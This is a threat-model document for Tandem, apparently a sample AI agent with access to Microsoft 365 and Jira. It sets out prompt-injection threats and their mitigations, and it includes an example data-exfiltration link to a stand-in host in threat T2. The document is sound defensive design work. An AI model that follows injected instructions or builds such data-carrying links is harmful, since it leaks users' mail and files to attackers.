# Threat model

This is the threat model for the Tandem sample: what it protects, who might attack it, how, and what stops them.
Each threat is written as "a threat source, with a prerequisite, can do an action, which leads to an impact", the
structure [Threat Composer](https://awslabs.github.io/threat-composer/) uses, so it can be imported there. The
controls are described in [security.md](security.md), and the accepted risks are in [SECURITY.md](../SECURITY.md).

Tandem is sample code. Use a test tenant and synthetic data only.

## What Tandem protects

| Asset | Where it is |
|---|---|
| The user's Microsoft 365 data: mail, calendar, files, Teams chats | Microsoft 365, reached only through Microsoft Graph as the user |
| The user's Jira data | Jira Cloud, reached only through the Jira Gateway target as the user |
| The user's tokens (Tandem API, Graph on-behalf-of, Atlassian) | AgentCore Identity token vault; never given to the model |
| Approval authority | The relay role's `kms:Sign` on the asymmetric signing key |
| Pending writes, approval requests, settings, alert rules | Amazon DynamoDB, encrypted with the customer managed data key |
| Conversation and preferences | AgentCore Memory, encrypted with the data key |
| The integrity of what reaches other people (mail, invites, posts, tickets) | Cards, signed approvals, AgentCore Policy |

## Who might attack it

| Source | What they can do |
|---|---|
| **External sender** | Put text in front of the model: an email, a Teams message, a shared file, a web page or a search result. This is indirect prompt injection. |
| **Internet caller** | Send requests to the public API Gateway endpoints, or to the AgentCore Runtime and Gateway endpoints. |
| **Another tenant user** | Sign in to the web chat or the approval page with a valid work account, but not as the user under attack. |
| **AWS insider** | Hold IAM permissions in the account that runs Tandem: read logs, WAF data, DynamoDB items, or call AgentCore APIs. |
| **Compromised dependency** | Run code inside a Lambda function or the agent Runtime through a malicious package. |

## Threats and mitigations

| ID | Threat | Mitigations | Residual risk |
|---|---|---|---|
| T1 | An **external sender**, with an email the user asks Tandem to read, can steer the model to **send, post, invite or create a ticket** for an attacker, which leads to data reaching the attacker. | The model has no write tools (tool filter in code, Cedar default deny). `propose_*` tools only store a pending write and show a card with values read in code. Anything that reaches another person needs the user's click, signed by the relay with KMS and used once (`gateway.RULES`, `p3-*.cedar` require `decision: "click"`). Guardrails screens Teams post text for prompt injection. | The user approves a card without reading it. The card shows the real recipients and text. |
| T2 | An **external sender** can make the answer contain **a link that carries data** (`https://attacker.example/?d=...`), which leads to the data reaching the attacker after one click. | A link stays clickable only when its URL appeared in a tool result of the same turn. Every other link loses its URL (`src/tandem/links.py`, audited as `links_removed`). The web chat renders text with `textContent` only, under a strict CSP. | A link that a tool did return can point to an attacker's own page, but it carries no data the model added. |
| T3 | An **external sender** can steer the model to put **mail text into a web search query**, which leads to that text leaving the Microsoft 365 boundary. | AgentCore Web Search serves queries inside AWS from an Amazon-operated index and doesn't send them to a third-party search engine. Prompt rules and a Guardrails-backed Cedar `forbid` keep personal, financial and credential data out. `webSearch: off` removes web search. | Business text can reach AWS Web Search, inside the same AWS boundary that already processes it for the model. No attacker can read the query. |
| T4 | An **external sender** can trigger an **automatic write** in Allowed mode, which leads to data reaching another person without a click. | Allowed mode covers only actions that stay with the user: saving drafts, moving or flagging mail, and saving files to the `Tandem` folder in their own OneDrive (`config.ALLOWED_ACTIONS`, `gateway.auto_tool`). | An unwanted draft, mail move or file in the user's own mailbox or OneDrive. It can be undone, and no one else sees it. |
| T5 | An **external sender** can steer the **website task** to another site or other values, which leads to data being submitted somewhere else. | Only recipes defined in code run. Values are validated, the approval binds the site, recipe and values, and every page request is paused over the Chrome DevTools Protocol and allowed only on the recipe's own https origin. | The Browser runs outside the VPC (`PUBLIC` mode), so the origin check is its only egress control. |
| T6 | A **compromised dependency**, running inside a Lambda function or the Runtime, can **send tokens or data out**, which leads to account takeover or data loss. | Dependencies are hash-locked in `uv.lock` and installed with `--require-hashes`, and the CDK toolchain and uv are pinned. Only one NAT exit exists, and the DNS Firewall blocks every name outside the allowlist by default. The allowlist names each AWS service Tandem uses and its own Gateway host, not `*.amazonaws.com`. | A connection to a literal IP address bypasses DNS filtering, and any S3 bucket name still resolves (the other AWS names are exact). Production: egress filtering by TLS server name, and an S3 gateway endpoint policy. |
| T7 | An **AWS insider**, allowed to read WAF data, can **copy a user's bearer token from a request sample**, which leads to reading that user's mail through the Gateway. | WAF request sampling is off on the web ACL and every rule. The Runtime and Gateway also require `azp` = the Tandem API app. | The web chat and the vault share a client, so a token leaked another way would still pass the `azp` check. Production: a separate web-chat app registration. |
| T8 | An **internet caller** or a **compromised agent** can **replay or alter a signed approval**, which leads to a second or different write. | Approvals are relay-signed, expire in 15 minutes, carry a nonce the Approvals target spends once, and bind the payload hash and the fields Policy compares. The pending action moves to `running` in one conditional update. Each `p3-*.cedar` rule permits one write per recorded approval. | Policy compares only the tool and one or two fields. The full values are checked by Tandem's code (see T12). |
| T9 | A **confused deputy**: the relay or the Approvals target acts for the wrong user, which leads to one user's approval acting for another. | The relay takes the user id only from a verified Bot Framework or Entra token, and fetches only that user's token. Every store is keyed by the verified object id. The decide path refuses an approval whose user differs from the caller. | The Approvals target can't see the Gateway caller; this rests on Policy sessions being bound to the principal. Identity is not cryptographic end to end. |
| T10 | An **external sender** can **spoof the Jira approver's email reply**, which leads to a ticket moving without the approver. | Email replies are not read. The approver opens a link and signs in. The relay shows and accepts a decision only when the signed-in object id equals `approver_oid` in the relay-signed watch and differs from the requester's. Every mismatch gets the same 404. The relay signs the decision; the Approvals target checks both signatures, spends the decision's nonce and consumes the watch once. | None known. A forwarded link is useless to anyone else, because it carries no secret. |
| T11 | **Another tenant user** can **open someone else's approval link, web chat results or chats**, which leads to reading another user's data. | Web chat results, history and chats are keyed by the caller's verified object id. The approval page answers only the named approver. Teams works in personal chats only, so nobody can click another user's card. | None known. |
| T12 | A **compromised agent**, holding a user's token and one approval, can **change the fields Policy doesn't compare**, such as an invite's attendees, which leads to a different write than the one approved. | The model can't call write tools. Tandem's code writes from the stored payload after checking its hash. The approval is single use and expires in 15 minutes. | Accepted for a sample. Production: a write target that runs the relay-signed payload itself. |
| T13 | An **AWS insider**, allowed `GetWorkloadAccessTokenForUserId` on the relay workload, can **obtain any signed-in user's token**, which leads to acting as that user. | In the stack only the relay role has this permission. The jobs Lambda doesn't. The signing key's policy denies `kms:Sign` to everyone except the relay role, so the insider still can't approve a write. | Accepted. Production: CloudTrail alerts on other callers, a dedicated account, and SCPs. |
| T14 | An **AWS insider**, with broad KMS rights, can **decrypt stored state**, which leads to reading pending writes and conversation. | A customer managed key encrypts every store and log group. The key policy keeps the default root statement, so access goes through IAM. | Accepted (default key policy). Production: key administration scoped to a deployment role, and `kms:ViaService` conditions. |
| T15 | An **admin's switch** is bypassed, which leads to a turned-off action running anyway. | The relay refuses disabled actions, and a Cedar `forbid` rule blocks their tools at the Gateway. `jira_ticket` covers every Jira write and the approval email. If the admin table can't be read, every automatic action is off. | None known. |
| T16 | An **internet caller** can **flood the API or run up costs**, which leads to an outage or a large bill. | WAF rate limit (2,000 requests per 5 minutes per IP) and managed rules, API Gateway throttling, a fixed research search budget, and Lambda and Runtime timeouts. | The fixed costs (NAT gateway, interface endpoints) remain while the stack is deployed. |
| T17 | **Another tenant user**, whose account or session is compromised, can **sign in to Tandem with no consent prompt**, because an administrator granted the Tandem API app's 19 delegated Microsoft Graph permissions for the whole tenant, which leads to Tandem reading that user's mail, calendar, Teams chats and files for the attacker. | The permissions are delegated only, so Tandem can't do more than the signed-in user can, and it has no application permissions. The Tandem Bot app has no Graph permissions. The Runtime and Gateway accept only tokens issued to the Tandem API app (`azp`). Everything that reaches another person needs a click on a card, and the model has no write tools. Conditional Access policies for the app apply to the sign-in like any Entra application. | Accepted for a sample in a test tenant. Consent is silent and tenant wide, and by default every user in the tenant may sign in; reads need no click, and an attacker who holds the session can also click the cards. Production: **Assignment required** on the Tandem API enterprise application with a pilot group, Conditional Access, only the permissions in use, and alerts on consent and redirect URI changes in the Entra audit log. |

## Data that leaves AWS

| Destination | What goes there | Why |
|---|---|---|
| Microsoft Graph and Entra ID | Graph calls as the user, token exchanges | Reading and writing the user's Microsoft 365 data |
| Microsoft Bot Connector | Tandem's replies and cards | Teams messages |
| Jira Cloud (optional) | Jira calls as the user | Tickets, comments and approved moves |
| CMS Coverage API | Requests for public reports; no user data | Document alerts |
| The website task's site (example: httpbin.org) | The values the user approved on the card | The approved website task |

## How long data is kept

| Data | Kept for | Where it's set |
|---|---|---|
| Pending writes, including payloads | 15 minutes to approve, then 7 days until TTL deletion | `src/tandem/state.py` (`PENDING_SECONDS`, `PENDING_KEEP_SECONDS`) |
| Jira approval requests (signed watch, ticket, approver address and object id) | Up to 30 days | `src/tandem/state.py` (`WATCH_MAX_SECONDS`) |
| Approval nonces | 24 hours after expiry | `src/tandem/state.py` (`NONCE_SECONDS`) |
| Failed relay jobs, including the user's request text | 14 days | `infra/tandem_stack.py` (`RelayFailedJobs` queue) |
| Conversation and preferences (Memory events) | 30 days | `infra/tandem_stack.py` (`event_expiry_duration`) |
| Notices for the web chat | 30 days | `src/tandem/state.py` (`ALERT_SECONDS`) |
| Audit, access, DNS query and Runtime logs | `logRetentionDays` (default 30) | `infra/cdk.json` |

## Not covered by this model

Tandem has had no penetration test, no load test and no live evaluation of the model under prompt injection. The unit
tests check the controls that don't depend on the model: cards, signatures, single use, the link control, Allowed
mode limits and the approval page.
